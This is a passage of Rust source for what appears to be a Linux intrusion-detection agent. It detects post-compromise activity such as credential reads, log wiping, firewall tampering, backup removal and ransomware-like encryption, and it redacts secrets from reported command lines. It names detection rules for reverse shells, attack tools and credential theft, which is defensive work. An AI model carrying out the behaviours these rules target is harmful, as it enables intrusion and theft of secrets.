//! What only the extended profile looks for (Linux): what an intruder does
//! once they are in, told by what it does to the host and not by the command
//! that did it.
//!
//! Much of it is what administrators do as well. So nothing here is rated
//! critical, a package manager is asked before a changed file is reported,
//! and what happens every day is reported once. None of it runs, listens or
//! costs anything unless one of its rules is on.

#[cfg(test)]
pub(super) mod anything;
mod apps;
mod arguments;
mod ask;
mod campaign;
pub(super) mod code;
pub(super) mod commands;
pub mod decoys;
mod defenses;
mod encryption;
pub(super) mod files;
mod firewall;
mod fresh;
mod guests;
mod hooks;
mod metadata;
mod orders;
pub mod places;
mod programs;
mod recovery;
pub(super) mod secrets;
mod sends;
mod starts;
mod startup;
mod told;
mod traces;
mod tunnels;
mod web;

use super::fim::Fim;
use super::kevents;
use super::mask;
use super::procs::{self, Captured};
use super::rule_active;
use crate::config::{Config, ShowChanges};
use crate::packages::Packages;
use crate::state::{plain, State};
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet, VecDeque};
use std::path::{Path, PathBuf};
use std::sync::OnceLock;
use std::time::{Duration, Instant};
use tripvex_common::{Finding, ProcInfo};

pub use ask::{Held, NOTICED};
pub use defenses::{switched_off, RULE as TOOL_OFF_RULE};
pub use hooks::watches;
#[cfg_attr(not(target_os = "linux"), allow(unused_imports))]
pub use starts::is_loader;
#[cfg(target_os = "linux")]
pub use startup::changed_at_home;
pub use told::{today, Daily, Told};

pub const NEW_PROGRAM_RULE: &str = "proc.new_program";

/// Every rule that is judged here (`fim.run_hook` with the help of
/// `detect::fim`).
pub const RULES: &[&str] = &[
    starts::SERVICE_RULE,
    apps::RULE,
    starts::UPLOAD_RULE,
    starts::FIREWALL_RULE,
    NEW_PROGRAM_RULE,
    web::RULE,
    encryption::RULE,
    secrets::RULE,
    metadata::RULE,
    decoys::RULE,
    hooks::RULE,
    programs::PROGRAM_RULE,
    programs::SETUID_RULE,
    traces::LOG_RULE,
    traces::HISTORY_RULE,
    traces::DNS_RULE,
    traces::CONFIG_RULE,
    defenses::RULE,
    campaign::RULE,
    sends::DROP_RULE,
    tunnels::RULE,
    recovery::RULE,
    guests::RULE,
];

/// Of these rules only one reports a start (see `told::one_per_start`)...
const ONE_PER_START: &[&str] = &[
    apps::RULE,
    tunnels::RULE,
    campaign::RULE,
    sends::DROP_RULE,
    "cred.metadata",
    decoys::RULE,
    super::windows::starts::DUMP_RULE,
];
/// ... or an older one that is about the same start.
const TOGETHER_WITH: &[&str] = &[
    "proc.reverse_shell",
    "proc.socket_shell",
    "proc.attack_tool",
    "proc.ransomware_prep",
    "proc.lolbin",
    "proc.piped_shell",
    "proc.suspicious_path",
    "proc.service_dropped_exe",
    "proc.fileless",
    "proc.deleted_exe",
    "proc.hidden_exe",
];

/// One start, one finding. To be asked when the settings of the single rules
/// were applied: a finding that is switched off or turned down must not take
/// another one with it. `windows`: `proc.service_program` is new there.
pub fn one_per_start(
    found: Vec<Finding>,
    windows: bool,
    seen: impl Iterator<Item = (u32, u64)>,
) -> Vec<Finding> {
    let (mut new, mut with) = (ONE_PER_START.to_vec(), TOGETHER_WITH.to_vec());
    if windows { &mut new } else { &mut with }.push(starts::SERVICE_RULE);
    told::one_per_start(found, &new, &with, seen)
}

/// Are findings of this rule rated low that are most likely harmless?
pub fn rates_low(rule: &str) -> bool {
    RULES.contains(&rule) || rule == hooks::PROFILE_RULE
}

// ------------------------------------------------------------------ memory

/// Things that were seen once and need no second report, the latest at the
/// end. When there are too many, those not seen for the longest time go.
#[derive(Serialize, Deserialize, Default, Clone, Debug)]
#[serde(transparent)]
pub struct Book {
    seen: VecDeque<String>,
    #[serde(skip)]
    changed: bool,
}

const MAX_BOOK: usize = 1000;

impl Book {
    /// Note this. Is it new?
    fn learn(&mut self, what: String) -> bool {
        let what = crate::util::clip(&what, 500);
        if let Some(at) = self.seen.iter().position(|s| *s == what) {
            if let Some(s) = self.seen.remove(at) {
                self.seen.push_back(s);
            }
            return false;
        }
        while self.seen.len() >= MAX_BOOK {
            self.seen.pop_front();
        }
        self.changed = true;
        self.seen.push_back(what);
        true
    }

    /// Was this noted before? (It is not noted now.)
    fn knows(&self, what: &str) -> bool {
        let what = crate::util::clip(what, 500);
        self.seen.contains(&what)
    }
}

/// The configuration file as it was last seen, without its secret.
#[derive(Serialize, Deserialize, Default, Clone, Debug, PartialEq)]
#[serde(default)]
pub struct Settings {
    path: String,
    sha256: String,
    text: String,
}

/// What these rules remember, as part of the agent's state.
#[derive(Serialize, Deserialize, Default, Clone, Debug)]
#[serde(default)]
pub struct Memory {
    held: Vec<Held>,
    /// The first pass with these rules on is over.
    learned: bool,
    service_programs: Book,
    new_programs: Book,
    readers: Book,
    uploads: Book,
    scripts: Book,
    encrypters: Book,
    /// Logs that lost their content, with the time and how often.
    logs: Book,
    nameservers: Option<BTreeSet<String>>,
    /// What looks up host names, as /etc/nsswitch.conf names it.
    host_modules: Option<BTreeSet<String>>,
    config: Option<Settings>,
    /// Start-up files, where `detect::fim` does not look.
    startup: Option<startup::Seen>,
    /// Where each account signs in from (for `detect::logins`).
    pub(in crate::detect) sign_ins: super::usual::Usual,
    /// What the firewall kept out.
    keeps_out: Option<firewall::Both>,
    /// What protected this host.
    defenses: BTreeMap<String, defenses::Known>,
    /// The settings an agent left in the usual state directory were looked at.
    config_moved: bool,
    /// What `arguments` told, and the rules in there whose first pass is over.
    by_arguments: Told,
    looked: BTreeSet<String>,
    /// The last day on which the agent ran.
    runs_on: u64,
    /// The day on which `by_arguments` was last compared with all that runs.
    seen_running: u64,
    /// What was told about reads of credentials, where `readers` is not it,
    /// and the day from which on that was kept.
    told_secrets: Told,
    told_since: u64,
    /// Snapshots, backups and guests that were removed.
    removals: recovery::Removals,
    /// How much was reported today.
    daily: Daily,
    /// What applications run.
    apps: apps::Known,
    /// Findings that are not reported again for the same thing (`same_key`).
    told: Told,
    /// What the rules for Windows remember.
    windows: super::windows::Memory,
    /// It is still to be seen whether the firewall stays open.
    #[serde(skip)]
    firewall_waits: bool,
    /// The same for something else that protects this host.
    #[serde(skip)]
    defenses_wait: bool,
    /// Scripts that the web server wrote, until no more follow.
    #[serde(skip)]
    web_waits: bool,
    /// Snapshots or guests that were removed, until no more follow.
    #[serde(skip)]
    removals_wait: bool,
    #[serde(skip)]
    changed: bool,
}

impl Memory {
    /// Is something that was seen still being looked into?
    pub fn waits(&self) -> bool {
        self.firewall_waits
            || self.defenses_wait
            || self.web_waits
            || self.windows.waits()
            || self.removals_wait
            || self.held.iter().any(|h| !h.told)
    }

    /// A new baseline: all of it is learned again. How the agent was set
    /// stays, or `tripvex-agent baseline` would hide that this was changed.
    pub fn start_over(&mut self) {
        *self = Memory {
            config: self.config.take(),
            config_moved: self.config_moved,
            ..Default::default()
        };
    }

    /// These wait for the package managers' answer.
    fn hold(&mut self, new: impl IntoIterator<Item = Held>) {
        let before = self.held.len();
        self.held.extend(new);
        self.changed |= self.held.len() != before;
    }

    /// Days on which the agent did not run are none on which something was gone.
    /// (Nor are those by which a clock was ahead: that is taken back.)
    pub(super) fn runs_today(&mut self, today: u64) {
        if today < told::SANE_DAY || today == self.runs_on {
            return;
        }
        let missed = match today.checked_sub(self.runs_on) {
            Some(days) => days as i64 - 1,
            None => today as i64 - self.runs_on as i64,
        };
        if self.runs_on != 0 && missed != 0 {
            self.by_arguments.shift(missed);
            self.told_secrets.shift(missed);
            self.removals.told.shift(missed);
            self.told.shift(missed);
            self.apps.shift(missed);
            // (Nor did it learn anything on them.)
            if self.told_since != 0 {
                self.told_since = self.told_since.saturating_add_signed(missed).max(1);
            }
        }
        self.runs_on = today;
        self.changed = true;
    }

    /// The rules about secrets have seen by now what jobs and applications do
    /// with them, also those that run once a week. Until then what is told once
    /// is medium at most: it may be what this host does every day.
    fn knows_the_host(&mut self, today: u64) -> bool {
        const LEARN_DAYS: u64 = 8;
        // (Not set yet: that must not begin the time anew.)
        if today < told::SANE_DAY {
            return false;
        }
        if self.told_since == 0 || self.told_since > today {
            self.told_since = today;
            self.changed = true;
        }
        today - self.told_since >= LEARN_DAYS
    }

    fn take_changed(&mut self) -> bool {
        let mut changed = std::mem::take(&mut self.changed);
        for b in [
            &mut self.service_programs,
            &mut self.new_programs,
            &mut self.readers,
            &mut self.uploads,
            &mut self.scripts,
            &mut self.encrypters,
            &mut self.logs,
        ] {
            changed |= std::mem::take(&mut b.changed);
        }
        changed |= std::mem::take(&mut self.by_arguments.changed);
        changed |= std::mem::take(&mut self.told_secrets.changed);
        changed |= std::mem::take(&mut self.daily.changed);
        changed |= self.apps.take_changed();
        changed |= std::mem::take(&mut self.told.changed);
        changed |= std::mem::take(&mut self.windows.changed);
        changed |= self.removals.take_changed();
        changed
    }

    /// What the rules for Windows remember, and what was told.
    pub(super) fn of_windows(&mut self) -> (&mut super::windows::Memory, &mut Told, &mut Daily) {
        (&mut self.windows, &mut self.told, &mut self.daily)
    }

    /// Is this to be reported, or was the same thing before? `learn`: it is
    /// only noted. (For findings with a `same_key`.)
    pub(super) fn tell(&mut self, f: &Finding, learn: bool) -> bool {
        let user = f.evidence.get("user").map_or("", String::as_str);
        let (today, daily) = (today(), &mut self.daily);
        let room = || learn || daily.room(&f.rule, f.severity, user, today);
        let whose = self.told.whose(user, &f.key);
        self.told.tell_if(&whose, &f.key, today, room) && !learn
    }
}

/// A command line without the passwords in it: findings go to the server, and
/// from there to whoever is told.
fn shown(cmdline: &str) -> String {
    const NAMES: &[&str] = &[
        "password",
        "passwd",
        "passphrase",
        "secret",
        "token",
        "apikey",
        "api-key",
        "api_key",
        "access-key",
        "access_key",
        "authorization",
        "auth",
        "credential",
        "pwd",
        "pass",
    ];
    // (`-H "X-aws-ec2-metadata-token: x"`)
    let token = |w: &str| w.to_ascii_lowercase().ends_with("-token");
    let named = |w: &str| {
        let w = w.trim_start_matches('-').to_ascii_lowercase();
        NAMES
            .iter()
            .any(|n| w == *n || w.ends_with(n) || w.trim_end_matches(':').ends_with(n))
    };
    let program = cmdline.split_whitespace().next().unwrap_or_default();
    let program = crate::util::basename(program).to_string();
    let glued = ["mysql", "maria", "7z", "7za", "7zz", "sshpass"]
        .iter()
        .any(|p| program.starts_with(p));
    let login = ["curl", "wget", "smbclient", "lftp"].contains(&program.as_str());
    let mut out: Vec<String> = Vec::new();
    let mut next = false;
    let mut keep_first = false;
    for w in cmdline.split(' ') {
        if next && !w.is_empty() {
            // ("Authorization: Bearer x": the kind may stay.)
            if keep_first && ["Bearer", "Basic", "Token", "Digest"].contains(&w) {
                out.push(w.into());
                keep_first = false;
                continue;
            }
            let user = w.split_once(':').filter(|_| !keep_first);
            out.push(match user {
                Some((u, _)) if !u.is_empty() => format!("{}:***", u),
                _ => "***".into(),
            });
            (next, keep_first) = (false, false);
            continue;
        }
        // user:password@host
        if let Some((scheme, rest)) = w.split_once("://") {
            let host = rest.find('/').unwrap_or(rest.len());
            if let Some(at) = rest[..host].rfind('@') {
                let user = rest[..at].split(':').next().unwrap_or_default();
                out.push(format!("{}://{}:***{}", scheme, user, &rest[at..]));
                continue;
            }
        }
        if let Some((name, value)) = w.split_once('=') {
            if named(name) && !value.is_empty() {
                out.push(format!("{}=***", name));
                continue;
            }
        }
        if w.strip_prefix("pass:").is_some_and(|v| !v.is_empty()) {
            out.push("pass:***".into());
            continue;
        }
        if glued && w.len() > 2 && w.starts_with("-p") && !w.starts_with("-p-") {
            out.push("-p***".into());
            continue;
        }
        if let Some((name, _)) = w.split_once(':').filter(|(n, v)| token(n) && !v.is_empty()) {
            out.push(format!("{}:***", name));
            continue;
        }
        let header = w.trim_start_matches(['"', '\'']);
        if header.eq_ignore_ascii_case("authorization:")
            || header.eq_ignore_ascii_case("x-api-key:")
            || header.strip_suffix(':').is_some_and(token)
        {
            (next, keep_first) = (true, true);
        } else if w.starts_with("--") && named(w) || login && matches!(w, "-u" | "--user") {
            next = true;
        }
        out.push(w.into());
    }
    out.join(" ")
}

/// New lines of a file, for `Finding::changed_lines`: without secrets, and for
/// the server alone.
fn new_lines(new: &[String], style: mask::Style) -> String {
    let line = |l: &String| format!("+ {}", plain(&l.replace('\t', " "), 200));
    let lines = mask::lines(new.iter().take(20).map(String::as_str), style);
    let lines: Vec<String> = lines.iter().map(line).collect();
    let more = new.len() - lines.len();
    room_for(lines, more, MOST_LINES)
}

/// The server keeps 4,000 characters of them.
const MOST_LINES: usize = 3500;

/// As many of these lines as there is room for, and how many more there are.
fn room_for(mut lines: Vec<String>, mut more: usize, mut room: usize) -> String {
    let all = lines.len();
    lines.retain(|l| {
        let n = l.chars().count() + 1;
        room = room.saturating_sub(n);
        room > 0
    });
    more += all - lines.len();
    if more > 0 {
        lines.push(format!("({} more changed lines are not shown)", more));
    }
    lines.join("\n")
}

/// `watch.show_changes = "off"`: no lines of files at all.
fn without_lines(cfg: &Config, mut f: Finding) -> Finding {
    if cfg.watch.show_changes == ShowChanges::Off && !f.changed_lines.is_empty() {
        f.changed_lines.clear();
        let why = "show_changes is \"off\" under [watch]: look at the file itself";
        f.evidence.insert("not_shown".into(), why.into());
    }
    f
}

/// What goes out with a finding, without the passwords in it.
pub(super) fn tidy(mut f: Finding) -> Finding {
    const COMMANDS: &[&str] = &["started_by", "command", "commands", "ancestors"];
    for (k, v) in &mut f.evidence {
        if k.ends_with("cmdline") || COMMANDS.contains(&k.as_str()) {
            let lines = v.split('\n').map(shown);
            *v = lines.collect::<Vec<_>>().join("\n");
        }
    }
    f
}

/// The same text for the same thing in another version, or on another day.
pub(in crate::detect) fn without_numbers(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    // (And for names with a hash in them.)
    for word in s.split_inclusive(|c: char| !c.is_ascii_alphanumeric()) {
        let (w, end) = match word.char_indices().next_back() {
            Some((i, c)) if !c.is_ascii_alphanumeric() => word.split_at(i),
            _ => (word, ""),
        };
        let digits = w.bytes().filter(u8::is_ascii_digit).count();
        let hex = w.bytes().all(|b| b.is_ascii_hexdigit());
        let hash = w.len() >= 12 && digits >= 3 && hex;
        // A folder named after a commit, or at random by whatever made it:
        // /srv/releases/a3f9c1e/, /srv/ci/8f3kQz/. (Not "python3".)
        let mixed = || {
            let b = w.as_bytes();
            b.windows(2)
                .any(|p| p[0].is_ascii_digit() && p[1].is_ascii_alphabetic())
        };
        let folder = matches!(end, "/" | "\\")
            && digits > 0
            && ((7..=40).contains(&w.len()) && hex || w.len() >= 6 && mixed());
        if hash || folder {
            out.push('#');
        } else {
            for c in w.chars() {
                match c {
                    '0'..='9' if out.ends_with('#') => {}
                    '0'..='9' => out.push('#'),
                    c => out.push(c),
                }
            }
        }
        out.push_str(end);
    }
    out
}

/// A program under the same name after an update: without its version, the
/// hash in front of it in a Nix or Guix store, and whatever else changes with
/// each build. Good for knowing it again. It proves nothing: anybody can give
/// a file such a name.
pub(in crate::detect) fn same_program(path: &str) -> String {
    let path = path.trim_end_matches(" (deleted)");
    let of_store = ["/nix/store/", "/gnu/store/"].iter().find_map(|store| {
        let (hash, rest) = path.strip_prefix(store)?.split_once('-')?;
        let is = hash.len() == 32 && hash.bytes().all(|b| b.is_ascii_alphanumeric());
        is.then(|| format!("{}{}", store, rest))
    });
    let mut out = without_numbers(of_store.as_deref().unwrap_or(path));
    // (22.3 is 22.3.1 a month later.)
    while out.contains("#.#") {
        out = out.replace("#.#", "#");
    }
    out
}

// -------------------------------------------------------------- the engine

/// For the threads that hear of a start first.
static LISTENING: OnceLock<Config> = OnceLock::new();

/// Is it worth waiting a moment for the arguments of the program that is
/// starting?
#[cfg(target_os = "linux")]
pub fn wants_arguments(program: &str, ppid: u32, user: &str) -> bool {
    let Some(cfg) = LISTENING.get() else {
        return false;
    };
    let read = |pid: u32| {
        let stat = crate::util::read_lossy(format!("/proc/{}/stat", pid))?;
        let (name, ppid, start) = procs::parse_stat(&stat)?;
        let java = matches!(name.as_str(), "java" | "jsvc");
        Some(ProcInfo {
            pid,
            ppid,
            start,
            cmdline: if java {
                procs::read_proc(pid, &HashMap::new())?.cmdline
            } else {
                String::new()
            },
            // (Only this setting goes by it.)
            exe: match cfg.detect.service_names.is_empty() {
                true => String::new(),
                false => std::fs::read_link(format!("/proc/{}/exe", pid))
                    .map(|p| p.to_string_lossy().into_owned())
                    .unwrap_or_default(),
            },
            name,
            ..Default::default()
        })
    };
    let parent = || {
        let mut p = read(ppid)?;
        for _ in 0..starts::LAUNCHERS_DEEP {
            if !starts::launches(&p) {
                break;
            }
            p = read(p.ppid)?;
        }
        Some(p)
    };
    traces::worth_a_wait(program)
        || apps::worth_a_wait(program, ppid)
        || starts::worth_a_wait_for_root(program, user)
        || starts::worth_a_wait(program, parent, cfg)
}

/// Are any of these rules on?
#[cfg(target_os = "linux")]
pub fn listening() -> bool {
    LISTENING.get().is_some()
}

/// What busybox or toybox was told to be, once its arguments are there.
#[cfg(target_os = "linux")]
pub fn applet(p: &ProcInfo) -> Option<String> {
    let name = starts::name_of(p);
    (!starts::many_programs(&name)).then_some(name)
}

/// Programs that are being opened (process, path), all that were reported at
/// once.
#[cfg(target_os = "linux")]
pub fn opening<'a>(all: impl Iterator<Item = (u32, &'a str)> + Clone) {
    if LISTENING.get().is_some() {
        let _hangs = crate::util::at_work();
        all.clone().for_each(|(pid, p)| recovery::opened(p, pid));
        sends::first_look(all);
    }
}

/// A program is starting: note what only shows now.
#[cfg(target_os = "linux")]
pub fn starting(c: &Captured) {
    if LISTENING.get().is_some() {
        let _hangs = crate::util::at_work();
        programs::note_start(c.p.pid, &c.p.exe);
        sends::note(c);
        recovery::note(c);
    }
}

pub struct Extended {
    on: bool,
    first: bool,
    asker: ask::Asker,
    programs: programs::Programs,
    programs_read: bool,
    /// When all files were last looked at.
    walked_at: Option<Instant>,
    starts: starts::Starts,
    apps: apps::Apps,
    fresh: fresh::Fresh,
    polled: starts::Polled,
    encryption: encryption::Encryption,
    web: web::Web,
    secrets: secrets::Secrets,
    decoys: decoys::Decoys,
    logs: traces::Logs,
    histories: traces::Histories,
    config: traces::OwnConfig,
    startup: startup::Startup,
    firewall: firewall::Firewall,
    defenses: defenses::Defenses,
    recovery: recovery::Recovery,
    guests: guests::Guests,
    homes: Vec<PathBuf>,
    /// Those with credentials in them.
    secret_files: Vec<std::sync::Arc<secrets::Watched>>,
    /// `sudo`, `su`, `sshd` and the like of the last minute. They may be gone
    /// before it is asked who started the program that looked up the account.
    logins: VecDeque<(Instant, ProcInfo)>,
    lost_at: Option<Instant>,
}

/// The homes of users: those of accounts that can log in, and all in /home.
fn user_homes() -> Vec<PathBuf> {
    let mut out = homes();
    out.retain(|h| h != Path::new("/root"));
    let known: HashSet<PathBuf> = out.iter().cloned().collect();
    let more = std::fs::read_dir("/home").into_iter().flatten().flatten();
    out.extend(
        more.take(2000)
            .map(|e| e.path())
            .filter(|p| !known.contains(p)),
    );
    out
}

/// One entry for each directory, with the names of all.
fn merged(dirs: Dirs) -> Dirs {
    let mut m: BTreeMap<PathBuf, Option<BTreeSet<String>>> = Default::default();
    for (dir, names) in dirs {
        let have = m.entry(dir).or_insert_with(|| Some(BTreeSet::new()));
        match names {
            // All of its entries count.
            None => *have = None,
            Some(names) => {
                if let Some(have) = have {
                    have.extend(names);
                }
            }
        }
    }
    m.into_iter()
        .map(|(d, n)| (d, n.map(|n| n.into_iter().collect())))
        .collect()
}

/// Directories the kernel is to report changes in, each with the names that
/// matter there (`None`: all).
pub type Dirs = Vec<(PathBuf, Option<Vec<String>>)>;

/// Homes of the accounts that can log in, root's first.
fn homes() -> Vec<PathBuf> {
    let passwd = crate::util::read_lossy("/etc/passwd").unwrap_or_default();
    homes_in(&passwd)
}

fn homes_in(passwd: &str) -> Vec<PathBuf> {
    let mut out = vec![PathBuf::from("/root")];
    let mut known: HashSet<PathBuf> = out.iter().cloned().collect();
    for l in passwd.lines() {
        let f: Vec<&str> = l.split(':').collect();
        let [_, _, uid, _, _, home, shell] = f[..] else {
            continue;
        };
        let login =
            !shell.ends_with("/nologin") && !shell.ends_with("/false") && !shell.ends_with("/sync");
        let h = PathBuf::from(home);
        if (login || uid == "0")
            && h.components().count() >= 2
            && !known.contains(&h)
            && out.len() < 2000
        {
            // (A service account's home can be a directory of the system.)
            if !["/bin", "/sbin", "/usr", "/dev", "/proc", "/run", "/etc"]
                .iter()
                .any(|d| h.starts_with(d))
            {
                known.insert(h.clone());
                out.push(h);
            }
        }
    }
    out
}

impl Extended {
    /// Where none of these rules is on (they are for Linux), somebody else has
    /// to say what is left of `Memory`: the daily summaries, and that it
    /// changed.
    pub fn rest(&self, state: &mut State) -> Vec<Finding> {
        if self.on {
            return Vec::new();
        }
        let out = state.extended.daily.summaries();
        if state.extended.take_changed() {
            state.touch();
        }
        out
    }

    pub fn new(cfg: &Config) -> Extended {
        let mut rules = RULES.iter().chain(&[hooks::PROFILE_RULE]);
        let on = cfg!(target_os = "linux") && rules.any(|r| rule_active(cfg, r));
        let set = |r: &str| cfg.rules.get(r).is_some_and(|r| r.severity.is_some());
        let mut asker = ask::Asker::new(Packages::here_with_apk());
        asker.either = !set(NEW_PROGRAM_RULE) && !set(programs::PROGRAM_RULE);
        Extended {
            on,
            first: true,
            asker,
            programs: Default::default(),
            programs_read: false,
            walked_at: None,
            starts: Default::default(),
            apps: Default::default(),
            fresh: Default::default(),
            polled: Default::default(),
            encryption: Default::default(),
            web: Default::default(),
            secrets: Default::default(),
            decoys: Default::default(),
            logs: Default::default(),
            histories: Default::default(),
            config: traces::OwnConfig::new(traces::own_config()),
            startup: Default::default(),
            firewall: Default::default(),
            defenses: Default::default(),
            recovery: Default::default(),
            guests: Default::default(),
            homes: Vec::new(),
            secret_files: Vec::new(),
            logins: VecDeque::new(),
            lost_at: None,
        }
    }

    /// What started and what the kernel reported since the last pass.
    pub fn fast(
        &mut self,
        cfg: &Config,
        state: &mut State,
        started: &[Captured],
        all: &[ProcInfo],
    ) -> Vec<Finding> {
        let mut out = Vec::new();
        if !self.on {
            return out;
        }
        let active = |r: &str| rule_active(cfg, r);
        let memory = &mut state.extended;
        let now = Instant::now();
        // (The time to learn begins now, not when there is something to tell.)
        memory.knows_the_host(today());
        let on = starts::On {
            service: active(starts::SERVICE_RULE),
            upload: active(starts::UPLOAD_RULE),
            firewall: active(starts::FIREWALL_RULE),
            encryption: active(encryption::RULE),
        };
        // Those running that nobody reported as they started.
        let fresh = self.polled.fresh(all, started);
        let learn = !memory.learned;
        out.extend(self.starts.judge(cfg, on, started, memory, false));
        out.extend(
            self.starts
                .judge(cfg, on, &fresh, memory, learn || self.first),
        );
        // (What ran before the agent did was not started now.)
        if active(apps::RULE) && !self.first {
            let new = started.iter().chain(&fresh);
            let day = tripvex_common::now();
            out.extend(apps::here(|h| {
                self.apps.judge(cfg, new, memory, h, day, now)
            }));
        }
        out.extend(arguments::judge(
            cfg,
            started.iter().chain(&fresh),
            all,
            memory,
        ));
        let service = |a: &ProcInfo| {
            procs::is_service(a, cfg).is_some() || self.apps.of(a.pid, a.start).is_some()
        };
        if active(metadata::RULE) {
            use metadata::Now;
            let first = learn || self.first;
            let now = if first { Now::First } else { Now::Later };
            let all = started.iter().map(|c| (c, now));
            let ran = if first { Now::Learn } else { Now::Later };
            for (c, now) in all.chain(fresh.iter().map(|c| (c, ran))) {
                let here = metadata::here();
                out.extend(metadata::asked(c, cfg, memory, &service, here, now));
            }
        }
        if active(traces::LOG_RULE) {
            self.logs.started(started.iter().chain(&fresh), all);
        }
        // (Without an owner it can be what this agent read the rules with.)
        let own = self.firewall.asked();
        let rules = |c: &Captured| starts::changes_firewall(&c.p) && !(own && c.p.user.is_empty());
        if started.iter().chain(&fresh).any(rules) {
            self.firewall.touched();
        }
        // (A command alone is no finding: what counts is what the rules do
        // afterwards.)
        for f in std::mem::take(&mut out) {
            if f.rule == firewall::RULE {
                self.firewall.hint(f, now);
            } else {
                out.push(f);
            }
        }
        if active(firewall::RULE) {
            out.extend(self.firewall.answer(now, memory));
            memory.firewall_waits = self.firewall.waits();
        }
        if active(defenses::RULE) {
            self.defenses.heard(started.iter().chain(&fresh), now);
            out.extend(self.defenses.look(cfg, now, memory, all));
            memory.defenses_wait = self.defenses.waits(now);
        }
        let new = fresh.iter().filter(|_| !self.first);
        let new = started.iter().chain(new);
        let new = new.filter(|c| !procs::allowed(&c.p, cfg));
        if active(recovery::RULE) || active(guests::RULE) {
            let (r, g) = (&mut self.recovery, &mut self.guests);
            let now = tripvex_common::now();
            out.extend(removed(r, g, new, all, now, memory, active));
        }
        if active(NEW_PROGRAM_RULE) {
            let known = started.iter().chain(fresh.iter().filter(|_| !self.first));
            let known = known.filter(|c| !procs::allowed(&c.p, cfg));
            let new = self.fresh.judge(known, &mut memory.new_programs);
            memory.hold(new);
        }
        if active(programs::SETUID_RULE) {
            let exes: BTreeSet<&str> = started
                .iter()
                .map(|c| c.p.exe.as_str())
                .filter(|e| e.starts_with('/'))
                .collect();
            memory.hold(self.programs.started(exes.into_iter()));
        }

        note_logins(&mut self.logins, started, now);
        let mut opened = self.secrets.held();
        let mut written = Vec::new();
        if active(web::RULE) {
            self.web.started(cfg, started);
        }
        for e in files::take() {
            match e {
                files::Event::Script(w) => self.web.note(w, now),
                files::Event::Scrambled(mut i) => {
                    // (It can be gone before anybody asks who it is.)
                    if i.by.start == 0 || i.by.cmdline.is_empty() {
                        let same = |c: &&Captured| {
                            c.p.pid == i.by.pid && (i.by.start == 0 || c.p.start == i.by.start)
                        };
                        if let Some(c) = started.iter().rfind(same) {
                            i.by = c.p.clone();
                        }
                    }
                    self.encryption.note(i);
                }
                files::Event::Program(p) => written.push(p),
                files::Event::Secret(o) => opened.push((o, None)),
            }
        }
        self.programs.note_written(written);
        for (mut o, mut above) in opened {
            if o.by.exe.is_empty() {
                o.by.exe = files::program_of(o.by.pid);
                o.by.name = crate::util::basename(&o.by.exe).to_string();
            }
            let start = started
                .iter()
                .rev()
                .find(|c| c.p.pid == o.by.pid && (o.by.start == 0 || c.p.start == o.by.start));
            if let Some(c) = start {
                o.by = secrets::together(&o.by, &c.p);
            }
            // (A `cat` is often gone before anybody can ask for its parent.)
            if o.by.ppid == 0 {
                o.by.ppid = kevents::started_by(o.by.pid).map_or(0, |(by, _)| by);
            }
            // (Not at once: a start is not always heard of first.)
            let settled = above.is_some() || o.at.elapsed() >= secrets::LATEST;
            if settled && o.by.exe.is_empty() && o.by.name.is_empty() {
                // (Not if its number went to one that ran nothing.)
                let same = |p: &&ProcInfo| {
                    kevents::started_by(p.pid).is_none_or(|(_, programs)| programs > 0)
                };
                let logins = self.logins.iter().map(|(_, p)| p).filter(same);
                let known = || {
                    logins
                        .clone()
                        .chain(all)
                        .chain(started.iter().map(|c| &c.p))
                };
                let ran = files::account_check(o.by.pid);
                if let Some(p) = what_it_was(o.by.pid, kevents::started_by, ran, known) {
                    o.by = p;
                    above = None;
                }
            }
            self.secrets.note(o, |by| {
                let known = start.map(|c| c.ancestors.clone());
                let known = known.filter(|a| !a.is_empty()).or(above);
                let known = known.unwrap_or_default();
                if known.first().is_some_and(was_read) {
                    return known;
                }
                let started_by = |pid| kevents::started_by(pid).map(|(by, _)| by);
                match ancestors(by, all, started, started_by) {
                    none if none.is_empty() => known,
                    found => found,
                }
            });
        }
        let start_up = startup_rules(cfg);
        if start_up.any() {
            let every = Duration::from_secs(cfg.detect.fim_interval_secs);
            out.extend(
                self.startup
                    .homes(start_up, user_homes, every, &mut memory.startup),
            );
            memory.changed |= std::mem::take(&mut self.startup.changed);
        }
        if active(web::RULE) {
            out.extend(self.web.judged(now, memory));
            memory.web_waits = self.web.waits();
        }
        if active(encryption::RULE) {
            out.extend(self.encryption.judged(now, encryption::Here::now));
        }
        if active(secrets::RULE) && !files::hears_opens() {
            for c in started {
                let dir = || secrets::dir_of(std::iter::once(&c.p).chain(&c.ancestors));
                for file in secrets::named(&c.p, &self.secret_files, &dir) {
                    let o = secrets::Opened {
                        file,
                        other: String::new(),
                        by: c.p.clone(),
                        at: now,
                        written: None,
                        changed: None,
                    };
                    self.secrets.note(o, |_| c.ancestors.clone());
                }
            }
        }
        if active(secrets::RULE) {
            for c in started {
                self.secrets.started(c, cfg, &service);
            }
            let secrets = &mut self.secrets;
            out.extend(secrets.judged(cfg, now, memory, &service, self.first));
        }
        if active(decoys::RULE) && cfg.honeytokens.enabled {
            let planted = &mut state.extra_decoys;
            let decoys = &mut self.decoys;
            out.extend(decoys.judged(cfg, planted, memory, started, self.first));
        }
        if active(traces::HISTORY_RULE) {
            out.extend(self.histories.settled());
        }
        if self
            .lost_at
            .is_none_or(|t| t.elapsed() > Duration::from_secs(3600))
        {
            let lost = files::lost();
            if lost > 0 {
                self.lost_at = Some(now);
                crate::warn!("written files and credential reads: there were more than could be looked at, some were missed (at least {} reports)", lost);
            }
        }
        out.extend(memory.daily.summaries());
        out.into_iter()
            .map(|f| without_lines(cfg, tidy(f)))
            .collect()
    }

    /// Who takes connections, as of this pass.
    #[cfg(target_os = "linux")]
    pub fn serving(
        &mut self,
        cfg: &Config,
        state: &mut State,
        listeners: &[tripvex_common::Listener],
        all: &[ProcInfo],
    ) {
        if self.on && apps::ASKED_BY.iter().any(|r| rule_active(cfg, r)) {
            self.apps
                .look(cfg, &mut state.extended.apps, listeners, all);
        }
    }

    /// The same where the kernel does not report starts: of all rules here
    /// only those that go by the arguments. `ended`: starts that something else
    /// told of, such as the event log. They are in no other list.
    #[cfg_attr(target_os = "linux", allow(dead_code))]
    pub fn elsewhere(
        &mut self,
        cfg: &Config,
        state: &mut State,
        ended: &[Captured],
        all: &[ProcInfo],
    ) -> Vec<Finding> {
        let memory = &mut state.extended;
        let fresh = self.polled.fresh(all, ended);
        let mut out = arguments::judge(cfg, ended.iter().chain(&fresh), all, memory);
